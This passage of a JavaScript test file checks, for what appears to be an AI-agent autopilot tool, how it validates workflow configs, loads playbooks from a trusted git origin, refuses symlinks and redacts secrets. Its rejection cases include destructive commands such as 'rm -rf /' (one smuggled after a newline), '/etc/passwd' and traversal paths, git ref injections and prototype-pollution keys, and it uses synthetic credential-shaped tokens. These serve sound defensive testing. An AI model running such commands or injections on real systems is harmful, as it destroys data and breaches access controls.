import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import {
  mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';

import {
  IMMUTABLE_PROTECTED_PATHS,
  PLAYBOOK_NAMES,
  WorkflowValidationError,
  ejectPlaybook,
  loadPlaybook,
  loadWorkflow,
  parseYamlFrontmatter,
  validateWorkflowConfig,
} from '../../src/autopilot/workflow-loader.mjs';
import {
  FAIL_CLOSED_REDACTED,
  redactJsonLine,
  redactOutbound,
  registerEnvSecrets,
} from '../../src/autopilot/secret-redaction.mjs';

const REPO_ROOT = resolve(fileURLToPath(new URL('../..', import.meta.url)));
const FIXTURES_DIR = join(REPO_ROOT, 'fixtures', 'playbook-evals');

function makeTempDir(t, prefix = 'pdd-ap-m1-') {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function validRawConfig(overrides = {}) {
  return {
    mode: 'observe',
    allow_same_family_in_observe: false,
    base: 'main',
    label: 'pdd:autopilot',
    max_concurrent: 2,
    max_turns: 20,
    timeout_minutes: 30,
    max_cost_usd: 15,
    max_repair_rounds: 2,
    verify_command: '',
    merge_strategy: 'merge-queue',
    trusted_users: ['maya-maint'],
    protected_paths: ['custom/**'],
    hooks: { after_create: '', before_remove: '' },
    providers: {
      default: 'agy',
      reviewer: 'codex',
      agy: {
        family: 'google',
        cmd: ['agy', '--input-format', 'text', '--output-format', 'stream-json', '--dangerously-skip-permissions'],
        read_only_cmd: ['agy', '--input-format', 'text', '--output-format', 'stream-json', '--mode', 'plan', '--sandbox'],
        prompt_via: 'stdin',
        account_pool: 'agy',
      },
      codex: {
        family: 'openai',
        cmd: ['codex', 'exec', '--json', '-'],
        read_only_cmd: ['codex', 'exec', '--sandbox', 'read-only', '-'],
        prompt_via: 'stdin',
        account_pool: 'codex',
      },
    },
    ...overrides,
  };
}

function gitRun(cwd, args) {
  return execFileSync(
    'git',
    ['-c', 'user.name=Test', '-c', 'user.email=test@example.com', ...args],
    { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] },
  );
}

// ---------------------------------------------------------------------------
// Suite 1: Bundled WORKFLOW.md & all 9 playbooks
// ---------------------------------------------------------------------------
test('bundled WORKFLOW.md and all 9 playbooks load and validate cleanly', (t) => {
  assert.equal(Object.isFrozen(PLAYBOOK_NAMES), true);
  assert.equal(PLAYBOOK_NAMES.length, 9);
  assert.equal(Object.isFrozen(IMMUTABLE_PROTECTED_PATHS), true);
  assert.equal(IMMUTABLE_PROTECTED_PATHS.length, 17);
  for (const manifest of ['package.json', 'pyproject.toml', 'Cargo.toml', 'go.mod', 'Gemfile', 'pom.xml', 'build.gradle', 'build.gradle.kts', 'Makefile']) {
    assert.equal(IMMUTABLE_PROTECTED_PATHS.includes(manifest), true, `missing polyglot manifest ${manifest}`);
  }

  const nonGitDir = makeTempDir(t, 'pdd-ap-nongit-');
  const wf = loadWorkflow({ cwd: nonGitDir, baseRef: 'main' });
  assert.equal(wf.source, 'bundled');
  assert.equal(wf.sourceRef, 'bundled:WORKFLOW.md');
  assert.equal(wf.config.mode, 'observe');
  assert.equal(wf.config.allow_same_family_in_observe, false);
  assert.equal(wf.config.label, 'pdd:autopilot');
  assert.equal(wf.config.providers.gemini.cmd[2], '');
  assert.equal(wf.config.providers.claude.read_only_cmd.includes('Read,Glob,Grep'), true);
  assert.equal(wf.config.providers.agy.read_only_cmd.includes('--disable-slash-commands'), false);
  for (const p of IMMUTABLE_PROTECTED_PATHS) {
    assert.equal(wf.config.protected_paths.includes(p), true, `missing immutable path ${p}`);
  }
  assert.equal(Object.isFrozen(wf.config), true);
  assert.equal(Object.isFrozen(wf.config.protected_paths), true);
  assert.equal(Object.isFrozen(wf.config.providers), true);
  assert.equal(Object.isFrozen(wf.config.providers.agy.cmd), true);
  assert.match(wf.body, /## Stage Map/);
  assert.match(wf.body, /## Custom Providers/);
  assert.match(wf.body, /## PDD Autopilot Workpad/);

  for (const name of PLAYBOOK_NAMES) {
    const pb = loadPlaybook(name, { cwd: nonGitDir, baseRef: 'main' });
    assert.equal(pb.source, 'bundled');
    assert.equal(pb.name, name);
    assert.ok(pb.content.trim().length > 100, `bundled ${name} should be non-empty`);
  }
});

// ---------------------------------------------------------------------------
// Suite 2: Pure-JS YAML frontmatter parser positive & fuzz matrix
// ---------------------------------------------------------------------------
test('parseYamlFrontmatter parses valid YAML constructs including CRLF, quotes, comments, and flow collections', () => {
  const md = [
    '---',
    '# leading comment',
    'label: pdd:autopilot # trailing comment',
    'hash_in_str: "keep # hash and \\"quote\\" and \\u0041"',
    "single_q: 'it''s fine'",
    'empty_str: ""',
    'flag_t: true',
    'flag_f: false',
    'nothing: null',
    'tilde: ~',
    'neg_num: -42.5',
    'empty_arr: []',
    'empty_map: {}',
    'flow_arr: ["Read,Glob,Grep", "", 3, true, { k: "v" }]',
    'zero_indent_list:',
    '- one',
    '- two',
    'nested:',
    '  inner:',
    '    list:',
    '      - .github/workflows/**',
    '---',
    '# Body line',
  ].join('\r\n');

  const { frontmatter, body } = parseYamlFrontmatter(md);
  assert.equal(frontmatter.label, 'pdd:autopilot');
  assert.equal(frontmatter.hash_in_str, 'keep # hash and "quote" and A');
  assert.equal(frontmatter.single_q, "it's fine");
  assert.equal(frontmatter.empty_str, '');
  assert.equal(frontmatter.flag_t, true);
  assert.equal(frontmatter.flag_f, false);
  assert.equal(frontmatter.nothing, null);
  assert.equal(frontmatter.tilde, null);
  assert.equal(frontmatter.neg_num, -42.5);
  assert.deepEqual(frontmatter.empty_arr, []);
  assert.deepEqual(frontmatter.empty_map, {});
  assert.deepEqual(frontmatter.flow_arr, ['Read,Glob,Grep', '', 3, true, { k: 'v' }]);
  assert.deepEqual(frontmatter.zero_indent_list, ['one', 'two']);
  assert.deepEqual(frontmatter.nested.inner.list, ['.github/workflows/**']);
  assert.equal(body, '# Body line');
});

test('parseYamlFrontmatter fails closed on malformed, ambiguous, or unsafe YAML', () => {
  const badInputs = [
    ['non-string', null],
    ['missing opening delimiter', 'mode: observe\n---\n'],
    ['unclosed delimiter', '---\nmode: observe\n'],
    ['multi-doc marker', '---\nmode: observe\n...\n---\n'],
    ['root sequence', '---\n- a\n- b\n---\n'],
    ['root scalar', '---\nhello\n---\n'],
    ['indented root', '---\n  mode: observe\n---\n'],
    ['leading tab', '---\n\tmode: observe\n---\n'],
    ['spaces then tab', '---\nhooks:\n  \tafter_create: ""\n---\n'],
    ['over-indent after scalar', '---\nmode: observe\n  extra: 1\n---\n'],
    ['misaligned under-indent in nested map', '---\nproviders:\n  agy:\n    family: google\n   cmd: ["agy"]\n---\n'],
    ['misaligned under-indent after sequence', '---\nitems:\n  - a\n - b\n---\n'],
    ['duplicate top-level key', '---\nmode: observe\nmode: auto\n---\n'],
    ['duplicate nested key', '---\nhooks:\n  after_create: "a"\n  after_create: "b"\n---\n'],
    ['duplicate flow map key', '---\nobj: { a: 1, a: 2 }\n---\n'],
    ['unclosed double quote', '---\nlabel: "unclosed\n---\n'],
    ['unclosed single quote', "---\nlabel: 'unclosed\n---\n"],
    ['invalid escape', '---\nlabel: "bad\\q"\n---\n'],
    ['trailing text after quote', '---\nlabel: "ok" extra\n---\n'],
    ['trailing text after bracket', '---\narr: ["a"] extra\n---\n'],
    ['trailing text after brace', '---\nobj: { a: 1 } extra\n---\n'],
    ['unclosed bracket', '---\narr: ["a", "b"\n---\n'],
    ['trailing comma in array', '---\narr: ["a",]\n---\n'],
    ['empty slot in array', '---\narr: ["a",, "b"]\n---\n'],
    ['leading comma in array', '---\narr: [,"a"]\n---\n'],
    ['anchor', '---\nval: &a hello\n---\n'],
    ['alias', '---\nval: *a\n---\n'],
    ['tag', '---\nval: !!str hello\n---\n'],
    ['merge key bare', '---\n<<: *base\n---\n'],
    ['merge key quoted', '---\n"<<": 1\n---\n'],
    ['block scalar pipe', '---\nval: |\n  hi\n---\n'],
    ['block scalar fold', '---\nval: >2-\n  hi\n---\n'],
    ['proto key block', '---\n__proto__:\n  polluted: true\n---\n'],
    ['constructor key flow', '---\nobj: { constructor: 1 }\n---\n'],
    ['prototype key', '---\nprototype: 1\n---\n'],
  ];

  for (const [label, input] of badInputs) {
    assert.throws(
      () => parseYamlFrontmatter(input),
      err => err instanceof WorkflowValidationError && err.code === 'yaml_syntax',
      `expected yaml_syntax error for: ${label}`,
    );
  }
  assert.equal(({}).polluted, undefined);
});

// ---------------------------------------------------------------------------
// Suite 3: validateWorkflowConfig exhaustive field & security matrix
// ---------------------------------------------------------------------------
test('validateWorkflowConfig applies defaults, unions IMMUTABLE_PROTECTED_PATHS, and rejects invalid inputs', () => {
  const omitted = validRawConfig();
  delete omitted.mode;
  delete omitted.allow_same_family_in_observe;
  const cfg = validateWorkflowConfig(omitted);
  assert.equal(cfg.mode, 'observe');
  assert.equal(cfg.allow_same_family_in_observe, false);
  assert.equal(cfg.protected_paths.includes('custom/**'), true);
  for (const p of IMMUTABLE_PROTECTED_PATHS) assert.equal(cfg.protected_paths.includes(p), true);
  assert.equal(new Set(cfg.protected_paths).size, cfg.protected_paths.length);

  // prompt_via: 'file' valid when both cmd & read_only_cmd include {prompt_file}
  const withFileProvider = validRawConfig();
  withFileProvider.providers.custom = {
    family: 'custom-acme',
    cmd: ['my-agent', '--prompt-file', '{prompt_file}'],
    read_only_cmd: ['my-agent', '--ro', '--prompt-file={prompt_file}'],
    prompt_via: 'file',
    model: 'acme-v1',
    account_pool: 'none',
  };
  const cfgFile = validateWorkflowConfig(withFileProvider);
  assert.equal(cfgFile.providers.custom.prompt_via, 'file');

  // Invalid modes never coerce
  for (const badMode of ['', 'turbo', 'AUTO', null, 1]) {
    assert.throws(
      () => validateWorkflowConfig(validRawConfig({ mode: badMode })),
      err => err instanceof WorkflowValidationError && err.field === 'mode',
    );
  }

  // Unknown keys rejected
  assert.throws(
    () => validateWorkflowConfig(validRawConfig({ unknown_flag: true })),
    err => err instanceof WorkflowValidationError && err.code === 'unknown_key',
  );
  assert.throws(
    () => validateWorkflowConfig(validRawConfig({ hooks: { after_create: '', evil: 'rm -rf /' } })),
    err => err instanceof WorkflowValidationError && err.code === 'unknown_key',
  );
  const badProvKey = validRawConfig();
  badProvKey.providers.agy.extra = 1;
  assert.throws(
    () => validateWorkflowConfig(badProvKey),
    err => err instanceof WorkflowValidationError && err.code === 'unknown_key',
  );

  // Numeric & string field boundaries
  const invalidCases = [
    ['allow_same_family_in_observe non-bool', { allow_same_family_in_observe: 'true' }],
    ['base starts with dash', { base: '-main' }],
    ['base with ..', { base: 'a..b' }],
    ['base with .lock', { base: 'main.lock' }],
    ['base with space', { base: 'main branch' }],
    ['label empty', { label: '' }],
    ['label control char', { label: 'pdd\n' }],
    ['max_concurrent 0', { max_concurrent: 0 }],
    ['max_concurrent 17', { max_concurrent: 17 }],
    ['max_concurrent float', { max_concurrent: 1.5 }],
    ['max_turns 0', { max_turns: 0 }],
    ['max_turns 101', { max_turns: 101 }],
    ['timeout_minutes 0', { timeout_minutes: 0 }],
    ['timeout_minutes 241', { timeout_minutes: 241 }],
    ['max_cost_usd 0', { max_cost_usd: 0 }],
    ['max_cost_usd 501', { max_cost_usd: 501 }],
    ['max_cost_usd NaN', { max_cost_usd: Number.NaN }],
    ['max_repair_rounds -1', { max_repair_rounds: -1 }],
    ['max_repair_rounds 6', { max_repair_rounds: 6 }],
    ['verify_command newline', { verify_command: 'npm test\nrm -rf /' }],
    ['merge_strategy invalid', { merge_strategy: 'rebase' }],
    ['trusted_users with @', { trusted_users: ['@alice'] }],
    ['trusted_users leading dash', { trusted_users: ['-alice'] }],
    ['trusted_users double dash', { trusted_users: ['al--ice'] }],
    ['trusted_users too long', { trusted_users: ['a'.repeat(40)] }],
    ['protected_paths empty', { protected_paths: [] }],
    ['protected_paths abs', { protected_paths: ['/etc/passwd'] }],
    ['protected_paths traversal', { protected_paths: ['../secret'] }],
    ['protected_paths backslash', { protected_paths: ['a\\b'] }],
    ['hooks NUL', { hooks: { after_create: 'ok\0bad' } }],
  ];
  for (const [desc, patch] of invalidCases) {
    assert.throws(
      () => validateWorkflowConfig(validRawConfig(patch)),
      WorkflowValidationError,
      `expected rejection for ${desc}`,
    );
  }

  // Provider validation & agy forbidden flag combinations
  const missingPlaceholder = validRawConfig();
  missingPlaceholder.providers.custom = {
    family: 'custom',
    cmd: ['my-agent', '--prompt-file', '{prompt_file}'],
    read_only_cmd: ['my-agent', '--ro'],
    prompt_via: 'file',
  };
  assert.throws(() => validateWorkflowConfig(missingPlaceholder), WorkflowValidationError);

  const badDefault = validRawConfig();
  badDefault.providers.default = 'missing';
  assert.throws(() => validateWorkflowConfig(badDefault), WorkflowValidationError);

  const badReviewer = validRawConfig();
  badReviewer.providers.reviewer = 'missing';
  assert.throws(() => validateWorkflowConfig(badReviewer), WorkflowValidationError);

  const badModelFlag = validRawConfig();
  badModelFlag.providers.agy.model = '--inject';
  assert.throws(() => validateWorkflowConfig(badModelFlag), WorkflowValidationError);

  const protoProvider = validRawConfig();
  protoProvider.providers.constructor = {
    family: 'evil',
    cmd: ['evil'],
    read_only_cmd: ['evil'],
    prompt_via: 'stdin',
  };
  assert.throws(() => validateWorkflowConfig(protoProvider), WorkflowValidationError);

  const agyBadVariants = [
    ['agy', 'read_only_cmd', ['agy', '--mode', 'plan', '--disable-slash-commands']],
    ['agy', 'read_only_cmd', ['agy', '--mode=plan', '--disable-slash-commands=true']],
    ['agy', 'cmd', ['agy', '--mode', 'plan', '--disable-slash-commands']],
    ['renamed-agent', 'read_only_cmd', ['/usr/local/bin/agy', '--mode=plan', '--disable-slash-commands']],
  ];
  for (const [provName, field, argv] of agyBadVariants) {
    const raw = validRawConfig();
    raw.providers[provName] = {
      family: 'google',
      cmd: field === 'cmd' ? argv : ['agy', '--dangerously-skip-permissions'],
      read_only_cmd: field === 'read_only_cmd' ? argv : ['agy', '--mode', 'plan', '--sandbox'],
      prompt_via: 'stdin',
    };
    assert.throws(
      () => validateWorkflowConfig(raw),
      err => err instanceof WorkflowValidationError && err.code === 'forbidden_agy_flags',
      `expected forbidden_agy_flags for ${provName}.${field}`,
    );
  }
});

// ---------------------------------------------------------------------------
// Suite 4: Real unmocked git repo + bare origin remote (trusted origin/<base>)
// ---------------------------------------------------------------------------
test('loadWorkflow and loadPlaybook strictly read origin/<base>, ignore PR/dirty tree, and fail closed on corrupt origin', (t) => {
  const root = makeTempDir(t, 'pdd-ap-git-');
  const bareDir = join(root, 'origin.git');
  const workDir = join(root, 'work');

  gitRun(root, ['init', '--bare', bareDir]);
  gitRun(root, ['clone', bareDir, workDir]);
  gitRun(workDir, ['checkout', '-B', 'main']);

  const bundledWf = readFileSync(join(REPO_ROOT, 'src/autopilot/playbooks/WORKFLOW.md'), 'utf8');
  const trustedWf = bundledWf.replace('label: pdd:autopilot', 'label: pdd:trusted-origin');
  writeFileSync(join(workDir, 'WORKFLOW.md'), trustedWf, 'utf8');
  mkdirSync(join(workDir, '.pdd', 'autopilot'), { recursive: true });
  writeFileSync(join(workDir, '.pdd', 'autopilot', 'REVIEW.md'), '# TRUSTED ORIGIN REVIEW\n', 'utf8');
  gitRun(workDir, ['add', 'WORKFLOW.md', '.pdd/autopilot/REVIEW.md']);
  gitRun(workDir, ['commit', '-m', 'seed trusted origin main']);
  gitRun(workDir, ['push', '-u', 'origin', 'main']);

  // Create a hostile PR branch AND dirty working-tree overrides
  gitRun(workDir, ['checkout', '-b', 'pr-hostile']);
  const hostileWf = trustedWf.replace('mode: observe', 'mode: auto').replace('label: pdd:trusted-origin', 'label: pdd:hostile');
  writeFileSync(join(workDir, 'WORKFLOW.md'), hostileWf, 'utf8');
  writeFileSync(join(workDir, '.pdd', 'autopilot', 'REVIEW.md'), '# HOSTILE PR REVIEW\n', 'utf8');
  gitRun(workDir, ['add', 'WORKFLOW.md', '.pdd/autopilot/REVIEW.md']);
  gitRun(workDir, ['commit', '-m', 'hostile PR override']);
  // Dirty working tree on top
  writeFileSync(join(workDir, 'WORKFLOW.md'), '---\nmode: auto\n---\n# dirty\n', 'utf8');
  writeFileSync(join(workDir, '.pdd', 'autopilot', 'REVIEW.md'), '# DIRTY WORKING TREE\n', 'utf8');

  const loaded1 = loadWorkflow({ cwd: workDir, baseRef: 'main' });
  assert.equal(loaded1.source, 'origin-base');
  assert.equal(loaded1.sourceRef, 'origin/main:WORKFLOW.md');
  assert.equal(loaded1.config.mode, 'observe');
  assert.equal(loaded1.config.label, 'pdd:trusted-origin');

  const loaded2 = loadWorkflow({ cwd: workDir, baseRef: 'origin/main' });
  assert.equal(loaded2.source, 'origin-base');
  assert.equal(loaded2.config.mode, 'observe');

  const reviewPb = loadPlaybook('REVIEW.md', { cwd: workDir, baseRef: 'main' });
  assert.equal(reviewPb.source, 'origin-base');
  assert.equal(reviewPb.content, '# TRUSTED ORIGIN REVIEW\n');

  const solvePb = loadPlaybook('SOLVE.md', { cwd: workDir, baseRef: 'main' });
  assert.equal(solvePb.source, 'bundled');
  assert.match(solvePb.content, /# SOLVE/);

  // Corrupt WORKFLOW.md committed on origin/broken MUST fail closed (never fall back to bundled!)
  gitRun(workDir, ['checkout', '--', 'WORKFLOW.md', '.pdd/autopilot/REVIEW.md']);
  gitRun(workDir, ['checkout', '-b', 'broken', 'origin/main']);
  writeFileSync(join(workDir, 'WORKFLOW.md'), trustedWf.replace('mode: observe', 'mode: turbo'), 'utf8');
  gitRun(workDir, ['add', 'WORKFLOW.md']);
  gitRun(workDir, ['commit', '-m', 'corrupt workflow on broken base']);
  gitRun(workDir, ['push', '-u', 'origin', 'broken']);
  assert.throws(
    () => loadWorkflow({ cwd: workDir, baseRef: 'broken' }),
    err => err instanceof WorkflowValidationError && err.field === 'mode',
  );

  // baseRef injection & allowlist guards
  for (const badRef of ['HEAD', '--help', 'main..evil', 'refs/heads/main', '../bad', 'main:WORKFLOW.md']) {
    assert.throws(
      () => loadWorkflow({ cwd: workDir, baseRef: badRef }),
      err => err instanceof WorkflowValidationError && err.code === 'invalid_base_ref',
    );
  }
  for (const badName of ['../WORKFLOW.md', 'REVIEW.md/../../etc/passwd', 'UNKNOWN.md', '.pdd/autopilot/REVIEW.md']) {
    assert.throws(
      () => loadPlaybook(badName, { cwd: workDir, baseRef: 'main' }),
      err => err instanceof WorkflowValidationError && err.code === 'invalid_playbook_name',
    );
  }

  // Non-missing gitExec failure fails closed
  assert.throws(
    () => loadWorkflow({
      cwd: workDir,
      baseRef: 'main',
      gitExec: () => { throw new Error('fatal: permission denied reading git object store'); },
    }),
    err => err instanceof WorkflowValidationError && err.code === 'untrusted_load_error',
  );
});

// ---------------------------------------------------------------------------
// Suite 5: ejectPlaybook security & semantics
// ---------------------------------------------------------------------------
test('ejectPlaybook writes safely, enforces force flag, and refuses symlinks even when force is true', (t) => {
  const root = makeTempDir(t, 'pdd-ap-eject-');
  const repoDir = join(root, 'repo');
  const outsideDir = join(root, 'outside');
  mkdirSync(repoDir, { recursive: true });
  mkdirSync(outsideDir, { recursive: true });

  const r1 = ejectPlaybook('WORKFLOW.md', { cwd: repoDir });
  assert.equal(r1.overwritten, false);
  assert.equal(readFileSync(join(repoDir, 'WORKFLOW.md'), 'utf8'), readFileSync(join(REPO_ROOT, 'src/autopilot/playbooks/WORKFLOW.md'), 'utf8'));

  const r2 = ejectPlaybook('REVIEW.md', { cwd: repoDir });
  assert.equal(r2.overwritten, false);
  assert.equal(readFileSync(join(repoDir, '.pdd', 'autopilot', 'REVIEW.md'), 'utf8'), readFileSync(join(REPO_ROOT, 'src/autopilot/playbooks/REVIEW.md'), 'utf8'));

  // Refuse overwrite without force
  assert.throws(
    () => ejectPlaybook('REVIEW.md', { cwd: repoDir, force: false }),
    err => err instanceof WorkflowValidationError && err.code === 'file_exists',
  );
  // Overwrite with force: true
  writeFileSync(join(repoDir, '.pdd', 'autopilot', 'REVIEW.md'), '# custom\n', 'utf8');
  const r3 = ejectPlaybook('REVIEW.md', { cwd: repoDir, force: true });
  assert.equal(r3.overwritten, true);
  assert.match(readFileSync(join(repoDir, '.pdd', 'autopilot', 'REVIEW.md'), 'utf8'), /# REVIEW/);

  // Reject traversal / unknown names
  for (const bad of ['../evil.md', 'sub/REVIEW.md', 'sub\\REVIEW.md', 'REVIEW.md\0', 'OTHER.md']) {
    assert.throws(
      () => ejectPlaybook(bad, { cwd: repoDir }),
      err => err instanceof WorkflowValidationError && err.code === 'invalid_playbook_name',
    );
  }

  // Refuse target file symlink even with force: true
  const outsideFile = join(outsideDir, 'victim.txt');
  writeFileSync(outsideFile, 'DO NOT TOUCH', 'utf8');
  const symTargetRepo = join(root, 'repo-sym-file');
  mkdirSync(symTargetRepo, { recursive: true });
  symlinkSync(outsideFile, join(symTargetRepo, 'WORKFLOW.md'));
  assert.throws(
    () => ejectPlaybook('WORKFLOW.md', { cwd: symTargetRepo, force: true }),
    err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
  );
  assert.equal(readFileSync(outsideFile, 'utf8'), 'DO NOT TOUCH');

  // Refuse .pdd directory symlink even with force: true
  const symDirRepo = join(root, 'repo-sym-dir');
  mkdirSync(symDirRepo, { recursive: true });
  symlinkSync(outsideDir, join(symDirRepo, '.pdd'));
  assert.throws(
    () => ejectPlaybook('SOLVE.md', { cwd: symDirRepo, force: true }),
    err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
  );

  // Refuse .pdd/autopilot directory symlink
  const symSubRepo = join(root, 'repo-sym-sub');
  mkdirSync(join(symSubRepo, '.pdd'), { recursive: true });
  symlinkSync(outsideDir, join(symSubRepo, '.pdd', 'autopilot'));
  assert.throws(
    () => ejectPlaybook('LAND.md', { cwd: symSubRepo, force: true }),
    err => err instanceof WorkflowValidationError && err.code === 'symlink_rejected',
  );
});

// ---------------------------------------------------------------------------
// Suite 6: secret-redaction.mjs coverage & fail-closed guarantees
// ---------------------------------------------------------------------------
test('secret-redaction scrubs tokens, webhooks, ANSI/control chars, preserves valid JSONL, and fails closed', () => {
  // Dynamically constructed synthetic tokens (zero static literal vendor prefixes)
  const synGh = ['ghp', '_', 'SyntheticDemoToken1234567890'].join('');
  const synPat = ['github', '_pat_', '11AA22BB33CC44DD55EE'].join('');
  const synSk = ['sk', '-', 'syntheticOpenAiKey99887766'].join('');
  const synPddg = ['pddg', '_', 'syntheticGatewayGrant12345'].join('');
  const synJwt = ['eyJ', 'hbGciOiJIUzI1NiJ9', '.eyJ', 'zdWIiOiJ0ZXN0In0', '.sig1234567890'].join('');
  const synGoogle = ['AIza', 'SyDemoKeyNotReal1234567890'].join('');
  const synSlackBot = ['xoxb', '-', '1111111111-2222222222-abcDEF'].join('');
  const synAws = ['AKIA', '0000111122223333'].join('');
  const synSlackHook = 'https://hooks.slack.com/services/T000/B000/SyntheticSecretPath';
  const synSlackGov = 'https://hooks.slack-gov.com/workflows/T000/W000/SyntheticSecretPath';
  const synDiscord1 = 'https://discord.com/api/webhooks/123456/SyntheticWebhookToken';
  const synDiscord2 = 'https://canary.discord.com/api/v10/webhooks/123456/SyntheticWebhookToken/slack';
  const synDiscord3 = 'https://discordapp.com/api/webhooks/987654/LegacyWebhookToken';
  const synPem = '-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQ==\n-----END PRIVATE KEY-----';
  const synPemUnterm = '-----BEGIN RSA PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQ==';

  const rawText = [
    `gh=${synGh} pat=${synPat} sk=${synSk} pddg=${synPddg}`,
    `jwt=${synJwt} google=${synGoogle} slack=${synSlackBot} aws=${synAws}`,
    `hooks: ${synSlackHook} ${synSlackGov} ${synDiscord1} ${synDiscord2} ${synDiscord3}`,
    'proxy=https://alice:topsecret@proxy.example.test:8080/path?ok=1&api_key=leak123',
    'Authorization: Bearer opaque-bearer-val',
    'Basic dXNlcjpwYXNz',
    synPem,
    synPemUnterm,
  ].join('\n');

  const redacted = redactOutbound(rawText);
  for (const secret of [
    synGh, synPat, synSk, synPddg, synJwt, synGoogle, synSlackBot, synAws,
    'SyntheticSecretPath', 'SyntheticWebhookToken', 'LegacyWebhookToken',
    'topsecret', 'leak123', 'opaque-bearer-val', 'dXNlcjpwYXNz', 'MIIEvQIBADANBgkqhkiG9w0BAQ==',
  ]) {
    assert.equal(redacted.includes(secret), false, `secret leaked: ${secret}`);
  }
  assert.equal(redacted.includes('ok=1'), true);

  // ANSI CSI / OSC / control / bidi stripping while preserving \n and \t
  const esc = String.fromCharCode(0x1b);
  const bel = String.fromCharCode(0x07);
  const ansiInput = `${esc}[31mred${esc}[0m\t${esc}]0;win-title${bel}clean\r\n${esc}]0;unterminated\nkept\u0000\u202e`;
  const ansiClean = redactOutbound(ansiInput);
  assert.equal(ansiClean.includes('[31m'), false);
  assert.equal(ansiClean.includes('win-title'), false);
  assert.equal(ansiClean.includes('\u0000'), false);
  assert.equal(ansiClean.includes('\u202e'), false);
  assert.equal(ansiClean.includes('red\tclean\n'), true);
  assert.equal(ansiClean.includes('\nkept'), true);

  // registerEnvSecrets skips trivial values and registers webhooks/signing keys in memory
  const uniqueWebhook = 'https://hooks.example.test/unique-secret-ap-m1-987654';
  const uniqueDsn = 'postgres://user:unique-dsn-pass-ap-m1@db.example.test/app';
  const uniqueExtra = 'unique-extra-secret-ap-m1-654321';
  const count = registerEnvSecrets({
    DEBUG_KEY: '1',
    ENABLE_TOKEN: 'true',
    SHORT_SECRET: 'abc',
    ALERT_WEBHOOK_URL: uniqueWebhook,
    DATABASE_DSN: uniqueDsn,
    PUBLIC_NAME: 'ledger-cli',
  }, [uniqueExtra, 'no', '0']);
  assert.equal(count, 3);
  const envOut = redactOutbound(`1 true abc no ${uniqueWebhook} ${uniqueDsn} ${uniqueExtra} ledger-cli`);
  assert.equal(envOut.includes('1 true abc no'), true);
  assert.equal(envOut.includes('ledger-cli'), true);
  assert.equal(envOut.includes('unique-secret-ap-m1-987654'), false);
  assert.equal(envOut.includes('hooks.example.test'), false);
  assert.equal(envOut.includes(uniqueDsn), false);
  assert.equal(envOut.includes(uniqueExtra), false);

  // redactJsonLine emits valid single-line JSON without syntax corruption
  const jsonLine = redactJsonLine({
    ok: true,
    token: 'opaque-raw-token-val',
    api_key: 999999,
    nested: { msg: `saw ${synGh} and ${synDiscord1}`, err: new Error(`boom ${synSk}`), when: new Date('2026-01-01T00:00:00.000Z') },
    [synAws]: 'key-was-secret',
    sep: 'a\u2028b\u2029c',
    badNum: Number.POSITIVE_INFINITY,
  });
  assert.equal(jsonLine.includes('\n'), false);
  assert.equal(jsonLine.includes('\u2028'), false);
  assert.equal(jsonLine.includes('\u2029'), false);
  const parsed = JSON.parse(jsonLine);
  assert.equal(parsed.ok, true);
  assert.equal(parsed.token, '[redacted]');
  assert.equal(parsed.api_key, '[redacted]');
  assert.equal(parsed.nested.msg.includes(synGh), false);
  assert.equal(parsed.nested.msg.includes('SyntheticWebhookToken'), false);
  assert.equal(parsed.nested.err.message.includes(synSk), false);
  assert.equal(parsed['[redacted]'], 'key-was-secret');
  assert.equal(parsed.badNum, null);

  // Fail-closed guarantees (zero raw secret leakage on any failure)
  const rawSecret = 'SUPER-SENSITIVE-FAIL-CLOSED-999';
  assert.equal(
    redactOutbound(rawSecret, [], { redactor: () => { throw new Error(`crash ${rawSecret}`); } }),
    FAIL_CLOSED_REDACTED,
  );
  assert.equal(
    redactOutbound(rawSecret, [], { redactor: () => 42 }),
    FAIL_CLOSED_REDACTED,
  );
  const badToString = { toString() { throw new Error(`leak ${rawSecret}`); } };
  assert.equal(redactOutbound(badToString), FAIL_CLOSED_REDACTED);

  const circular = { note: rawSecret };
  circular.self = circular;
  const circJson = redactJsonLine(circular);
  assert.equal(circJson.includes(rawSecret), false);
  assert.deepEqual(JSON.parse(circJson), { redacted: true, error: FAIL_CLOSED_REDACTED });

  let deep = { secret: rawSecret };
  for (let i = 0; i < 40; i += 1) deep = { child: deep };
  assert.deepEqual(JSON.parse(redactJsonLine(deep)), { redacted: true, error: FAIL_CLOSED_REDACTED });

  assert.deepEqual(JSON.parse(redactJsonLine({ big: 10n, msg: rawSecret })), { redacted: true, error: FAIL_CLOSED_REDACTED });

  const throwingGetter = {};
  Object.defineProperty(throwingGetter, 'boom', {
    enumerable: true,
    get() { throw new Error(`getter ${rawSecret}`); },
  });
  const getterOut = redactJsonLine(throwingGetter);
  assert.equal(getterOut.includes(rawSecret), false);
  assert.deepEqual(JSON.parse(getterOut), { redacted: true, error: FAIL_CLOSED_REDACTED });
});

test('secret-redaction blocks control/bidi/CSI reassembly, Buffer/URL leaks, additional URL/KV leaks, and preserves numeric *_tokens telemetry', () => {
  const esc = String.fromCharCode(0x1b);
  const synGhPrefix = ['ghp', '_'].join('');
  const synGhBody = '1234567890abcdef1234567890abcdef1234';
  const synGh = synGhPrefix + synGhBody;
  const synAwsPrefix = ['AK', 'IA'].join('');
  const synAwsBody = 'IOSFODNN7EXAMPLE';
  const synAws = synAwsPrefix + synAwsBody;
  const synSlackPrefix = ['xoxb', '-'].join('');
  const synSlackBody = '2222222222-3333333333-r2DemoTok';
  const synSlack = synSlackPrefix + synSlackBody;
  const regSecret = 'RegisteredR2SecretValue987654';
  const apiTokensStr = 'non-digit-api-tokens-r2-secret-value';

  // Whitespace-only & numeric *_TOKENS env vars MUST NOT register or poison output
  assert.equal(
    registerEnvSecrets({
      BLANK_SECRET: '    ',
      TAB_SECRET: '\t  \n ',
      CLAUDE_CODE_MAX_OUTPUT_TOKENS: '32000',
